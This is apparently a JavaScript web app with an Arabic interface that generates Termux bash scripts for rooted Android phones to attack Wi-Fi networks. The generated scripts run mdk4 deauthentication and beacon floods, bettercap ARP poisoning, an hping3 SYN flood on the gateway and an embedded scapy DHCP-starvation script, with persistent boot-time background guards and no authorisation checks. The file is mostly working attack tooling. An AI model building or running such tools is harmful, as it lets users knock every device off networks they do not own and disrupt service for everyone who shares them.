const LS = 'netslayer_v3';

const FEATS = [
  {k:'router',    n:'قفل الراوتر بـ MAC',   c:'mid',  r:'يدوي',          mon:false, e:'الأقوى والأدوم: يبقى بعد إغلاق كل شيء وبعد إعادة تشغيل الراوتر'},
  {k:'onconnect', n:'قطع فوري عند الاتصال', c:'mid',  r:'root',          mon:false, e:'لحظة اتصال هاتفك بشبكة محجوبة يُقطع'},
  {k:'guard',     n:'حارس خلفي دائم',       c:'hard', r:'root + مراقبة', mon:true,  e:'يعيد الطرد دوريًا ويبقى بعد إغلاق التطبيق وبعد الإقلاع'},
  {k:'deauth',    n:'إغراق إلغاء المصادقة', c:'hard', r:'مراقبة',        mon:true,  e:'طرد كل الأجهزة نحو 60 مرة بالثانية'},
  {k:'beacon',    n:'منارات وهمية',         c:'hard', r:'مراقبة',        mon:true,  e:'إغراق قوائم الواي فاي بأسماء مزيفة'},
  {k:'dhcp',      n:'تجويع DHCP',           c:'mid',  r:'root',          mon:false, e:'لا جهاز جديد يحصل على عنوان'},
  {k:'arp',       n:'تسميم ARP',            c:'mid',  r:'root',          mon:false, e:'قطع الإنترنت عن الجميع'},
  {k:'syn',       n:'إغراق البوابة',        c:'mid',  r:'root',          mon:false, e:'تجميد لوحة الراوتر و DNS'},
  {k:'schedule',  n:'جدولة زمنية',          c:'mid',  r:'-',             mon:false, e:'تطبيق داخل نافذة وقت محددة فقط'}
];

const CHECKS = ['جمعت عناوين MAC','أضفت MAC هاتفي','فعّلت فلتر MAC','عطّلت WPS وأخفيت الاسم','غيّرت كلمة سر اللوحة'];

const NOTES = {
  install:'يُنشئ المجلد والملفات. نفّذه مرة واحدة فقط، وبعد أي تغيير في المفاتيح.',
  arm:'يشغّل الميزات المفعّلة فقط في الخلفية. الإيقاف الكامل من زر الإيقاف.',
  stop:'يقتل كل ما شغّله التطبيق ويعيد الشبكة لوضعها الطبيعي.',
  boot:'يجعل التشغيل تلقائيًا بعد كل إعادة تشغيل للهاتف (يحتاج تطبيق Termux:Boot).'
};

function defaults(){
  return {
    armed:false, mon:false,
    feats:{router:true,onconnect:false,guard:false,deauth:true,beacon:false,dhcp:true,arp:false,syn:false,schedule:false},
    bssid:'', ch:'6', gw:'192.168.1.1', ssids:[], checks:[false,false,false,false,false], log:[]
  };
}

let s = (() => {
  try {
    const raw = JSON.parse(localStorage.getItem(LS));
    return raw ? Object.assign(defaults(), raw) : defaults();
  } catch(e){ return defaults(); }
})();

let out = 'install';

const save = () => localStorage.setItem(LS, JSON.stringify(s));
const esc = v => String(v).replace(/[&<>"]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]));
const stamp = t => new Date(t).toLocaleTimeString('ar-EG',{hour:'2-digit',minute:'2-digit',second:'2-digit'});

const B  = () => s.bssid || 'BSSID';
const CH = () => s.ch || '6';
const GW = () => s.gw || '192.168.1.1';

function log(m){
  s.log.unshift({t:Date.now(), m});
  s.log = s.log.slice(0,80);
  save();
  renderLog();
}

function armBody(){
  const f = s.feats;
  const L = ['#!/data/data/com.termux/files/usr/bin/bash','cd ~/wifi-block','termux-wake-lock',
    './stop.sh 2>/dev/null','echo "$(date +%T) arm" >> guard.log'];

  if(f.guard){
    L.push('cat > guard.sh <<\'G\'','#!/data/data/com.termux/files/usr/bin/bash','cd ~/wifi-block',
      'while true; do','  su -c "aireplay-ng --deauth 8 -a $(cat bssid.txt) wlan0mon" >/dev/null 2>&1',
      '  sleep 20','done','G','chmod +x guard.sh');
  }
  if(f.onconnect){
    L.push('cat > watch.sh <<\'W\'','#!/data/data/com.termux/files/usr/bin/bash','cd ~/wifi-block','L=""',
      'while true; do',
      '  S=$(su -c "cmd wifi status" 2>/dev/null | sed -n \'s/.*SSID: "\\([^"]*\\)".*/\\1/p\' | head -1)',
      '  if [ -n "$S" ] && grep -qxF "$S" b.txt && [ "$S" != "$L" ]; then',
      '    su -c "cmd wifi disconnect"; echo "$(date +%T) kick $S" >> guard.log; L="$S"','  fi',
      '  [ -z "$S" ] && L=""','  sleep 2','done','W','chmod +x watch.sh');
  }
  if(f.guard)     L.push('nohup ./guard.sh >/dev/null 2>&1 & echo $! > pid.guard');
  if(f.onconnect) L.push('nohup ./watch.sh >/dev/null 2>&1 & echo $! > pid.watch');
  if(f.deauth)    L.push('su -c "mdk4 wlan0mon d -b bssid.txt -c ' + CH() + '" >/dev/null 2>&1 & echo $! > pid.deauth');
  if(f.beacon)    L.push('su -c "mdk4 wlan0mon b -c 1,6,11 -s 1200" >/dev/null 2>&1 & echo $! > pid.beacon');
  if(f.dhcp)      L.push('su -c "python dhcpstarve.py wlan0 300" >/dev/null 2>&1 & echo $! > pid.dhcp');
  if(f.arp)       L.push('su -c "bettercap -iface wlan0 -eval \'set arp.spoof.targets ' + GW() + '/24; arp.spoof on\'" >/dev/null 2>&1 & echo $! > pid.arp');
  if(f.syn)       L.push('su -c "hping3 -S --flood -p 80 ' + GW() + '" >/dev/null 2>&1 & echo $! > pid.syn');

  L.push('echo "$(date +%T) armed: ' + Object.keys(f).filter(k => f[k]).join(',') + '" >> guard.log');
  return L;
}

function stopBody(){
  return ['#!/data/data/com.termux/files/usr/bin/bash','cd ~/wifi-block',
    'for p in pid.*; do [ -f "$p" ] && kill "$(cat $p)" 2>/dev/null; rm -f "$p"; done',
    'pkill -f mdk4; pkill -f hping3; pkill -f bettercap; pkill -f dhcpstarve',
    'pkill -f guard.sh; pkill -f watch.sh','termux-wake-unlock',
    'echo "$(date +%T) disarmed" >> guard.log'];
}

const PY = [
'import sys, random',
'from scapy.all import Ether, IP, UDP, BOOTP, DHCP, RandMAC, sendp',
'iface = sys.argv[1]',
'n = int(sys.argv[2])',
'for i in range(n):',
'    mac = RandMAC()',
'    p = (Ether(dst="ff:ff:ff:ff:ff:ff", src=mac) /',
'         IP(src="0.0.0.0", dst="255.255.255.255") /',
'         UDP(sport=68, dport=67) /',
'         BOOTP(chaddr=mac, xid=random.getrandbits(32)) /',
'         DHCP(options=[("message-type","discover"),"end"]))',
'    sendp(p, iface=iface, verbose=0)'
];

function gen(){
  const f = s.feats;

  if(out === 'install'){
    const L = ['mkdir -p ~/wifi-block && cd ~/wifi-block',
      'pkg update -y >/dev/null && pkg install -y root-repo aircrack-ng mdk4 hping3 bettercap python tmux arp-scan',
      'pip install scapy'];

    if(f.dhcp){ L.push('', '# سكربت تجويع DHCP', "cat > dhcpstarve.py <<'P'", ...PY, 'P'); }
    if(f.onconnect){
      const list = s.ssids.length ? s.ssids.map(x => "'" + x + "'").join(' ') : "'SSID'";
      L.push('', '# قائمة الشبكات المحجوبة', 'printf \'%s\\n\' ' + list + ' > b.txt');
    }
    L.push('echo "' + B() + '" > bssid.txt');
    L.push('', '# سكربت التشغيل', "cat > arm.sh <<'EOF'", ...armBody(), 'EOF');
    L.push('', '# سكربت الإيقاف', "cat > stop.sh <<'EOF'", ...stopBody(), 'EOF');

    if(f.guard || f.onconnect){
      L.push('', '# بدء تلقائي', 'mkdir -p ~/.termux/boot');
      if(f.guard)     L.push('echo "~/wifi-block/guard.sh" > ~/.termux/boot/guard.sh');
      if(f.onconnect) L.push('echo "~/wifi-block/watch.sh" > ~/.termux/boot/watch.sh');
      L.push('chmod +x ~/.termux/boot/*.sh');
    }
    L.push('', 'chmod +x arm.sh stop.sh');
    return L.join('\n');
  }

  if(out === 'arm')  return 'cd ~/wifi-block\n./arm.sh';
  if(out === 'stop') return 'cd ~/wifi-block\n./stop.sh';

  return ['# ثبّت Termux:Boot ثم نفّذ التثبيت','ls ~/.termux/boot',
    '# لإلغاء البدء التلقائي:','rm -f ~/.termux/boot/*.sh'].join('\n');
}

function renderLog(){
  document.getElementById('logCount').textContent = s.log.length;
  document.getElementById('log').innerHTML = s.log.length
    ? s.log.map(l => '<div><time>' + stamp(l.t) + '</time><span>' + esc(l.m) + '</span></div>').join('')
    : '<div class="empty">لا أحداث</div>';
}

function render(){
  const f = s.feats;
  const cnt = Object.values(f).filter(Boolean).length;

  document.getElementById('sOn').textContent = cnt;
  document.getElementById('sMon').textContent = FEATS.filter(x => f[x.k] && x.mon).length;
  document.getElementById('sState').textContent = s.armed ? 'مُسلّح' : 'مُعطّل';
  document.getElementById('sState').style.color = s.armed ? 'var(--host-success)' : 'var(--host-fg-muted)';
  document.getElementById('armLbl').textContent = s.armed ? 'إيقاف الكل' : 'تسليح الكل';
  document.getElementById('armed').checked = s.armed;
  document.getElementById('monOk').checked = s.mon;
  document.getElementById('aBssid').value = s.bssid;
  document.getElementById('aCh').value = s.ch;
  document.getElementById('aGw').value = s.gw;
  document.getElementById('tgtPill').textContent = s.bssid ? 'محدد' : 'غير محدد';
  document.getElementById('tgtPill').className = 'pill' + (s.bssid ? ' live' : '');

  document.getElementById('feats').innerHTML = FEATS.map(x =>
    '<div class="feat ' + (f[x.k] ? '' : 'off') + '">' +
      '<div class="body"><b>' + x.n + '</b><div class="eff">' + x.e + '</div></div>' +
      '<span class="tag ' + x.c + '">' + x.r + '</span>' +
      '<label class="switch"><input type="checkbox" data-f="' + x.k + '" ' + (f[x.k] ? 'checked' : '') + '><span class="track"></span></label>' +
    '</div>').join('');

  document.getElementById('ssidList').innerHTML = s.ssids.length
    ? s.ssids.map(x => '<span class="tag" style="margin-left:5px">' + esc(x) +
        ' <b data-x="' + esc(x) + '" style="cursor:pointer;color:var(--host-error)">×</b></span>').join('')
    : '<span class="tiny muted">لا شبكات في الحاجب الشخصي</span>';

  document.getElementById('chkCount').textContent = s.checks.filter(Boolean).length + ' / 5';
  document.getElementById('checks').innerHTML = CHECKS.map((c,i) =>
    '<div class="row" style="padding:5px 0"><div class="chk ' + (s.checks[i] ? 'on' : '') +
    '" data-c="' + i + '"></div><span class="tiny">' + esc(c) + '</span></div>').join('');

  document.querySelectorAll('#outTabs button').forEach(b => b.classList.toggle('act', b.dataset.o === out));
  document.getElementById('out').textContent = gen();
  document.getElementById('outNote').textContent = NOTES[out];
  document.getElementById('outCount').textContent = cnt + ' ميزة';

  renderLog();
}

document.getElementById('feats').addEventListener('change', e => {
  const k = e.target.dataset.f;
  if(!k) return;
  s.feats[k] = e.target.checked;
  log((e.target.checked ? 'تفعيل: ' : 'إيقاف: ') + FEATS.find(x => x.k === k).n);
  save(); render();
});

document.getElementById('ssidList').addEventListener('click', e => {
  const x = e.target.dataset.x;
  if(!x) return;
  s.ssids = s.ssids.filter(v => v !== x);
  save(); render();
});

document.getElementById('checks').addEventListener('click', e => {
  const i = e.target.dataset.c;
  if(i === undefined) return;
  s.checks[+i] = !s.checks[+i];
  save(); render();
});

document.getElementById('armed').onchange = e => {
  s.armed = e.target.checked;
  log(e.target.checked ? 'تسليح الكل' : 'نزع السلاح');
  if(e.target.checked && !s.bssid) log('تنبيه: BSSID غير محدد');
  save(); render();
};

document.querySelectorAll('#outTabs button').forEach(b => {
  b.onclick = () => { out = b.dataset.o; render(); };
});

document.getElementById('aBssid').oninput = e => { s.bssid = e.target.value; save(); render(); };
document.getElementById('aCh').oninput    = e => { s.ch = e.target.value; save(); };
document.getElementById('aGw').oninput    = e => { s.gw = e.target.value; save(); render(); };

document.getElementById('monOk').onchange = e => {
  s.mon = e.target.checked;
  log(e.target.checked ? 'تأكيد وضع المراقبة' : 'إلغاء تأكيد وضع المراقبة');
  save(); render();
};

document.getElementById('addSsid').onclick = () => {
  const v = document.getElementById('aSsid').value.trim();
  if(!v) return;
  s.ssids.push(v);
  document.getElementById('aSsid').value = '';
  log('شبكة محجوبة: ' + v);
  save(); render();
};

document.getElementById('probeBtn').onclick = () => {
  document.getElementById('out').textContent = [
    'su -c id',
    'su -c "iw dev"',
    'su -c "airmon-ng start wlan0"',
    '# ظهور wlan0mon يعني أن وضع المراقبة مدعوم',
    'su -c "iw dev wlan0 scan | grep -E \'BSS|DS Parameter|SSID\'"',
    'ip route | grep default'
  ].join('\n');
  document.getElementById('outNote').textContent = 'نفّذ هذه الأسطر يدويًا في Termux ثم أعد التوليد.';
  out = 'probe';
  document.querySelectorAll('#outTabs button').forEach(b => b.classList.remove('act'));
};

document.getElementById('copyOut').onclick = async () => {
  try {
    await navigator.clipboard.writeText(document.getElementById('out').textContent);
    document.getElementById('outMsg').textContent = 'تم النسخ';
  } catch(e) {
    document.getElementById('outMsg').textContent = 'حدّد يدويًا';
  }
  setTimeout(() => document.getElementById('outMsg').textContent = '', 1600);
};

document.getElementById('expBtn').onclick = () => {
  const a = document.createElement('a');
  a.href = URL.createObjectURL(new Blob([JSON.stringify(s, null, 2)], {type:'application/json'}));
  a.download = 'netslayer.json';
  a.click();
};

document.getElementById('impBtn').onclick = () => document.getElementById('impFile').click();

document.getElementById('impFile').onchange = e => {
  const fl = e.target.files[0];
  if(!fl) return;
  const r = new FileReader();
  r.onload = () => {
    try { s = Object.assign(defaults(), JSON.parse(r.result)); save(); log('استيراد'); render(); }
    catch(err){ log('ملف غير صالح'); }
  };
  r.readAsText(fl);
};

render();
log('بدء الجلسة');

if('serviceWorker' in navigator){
  window.addEventListener('load', () => navigator.serviceWorker.register('sw.js').catch(() => {}));
}
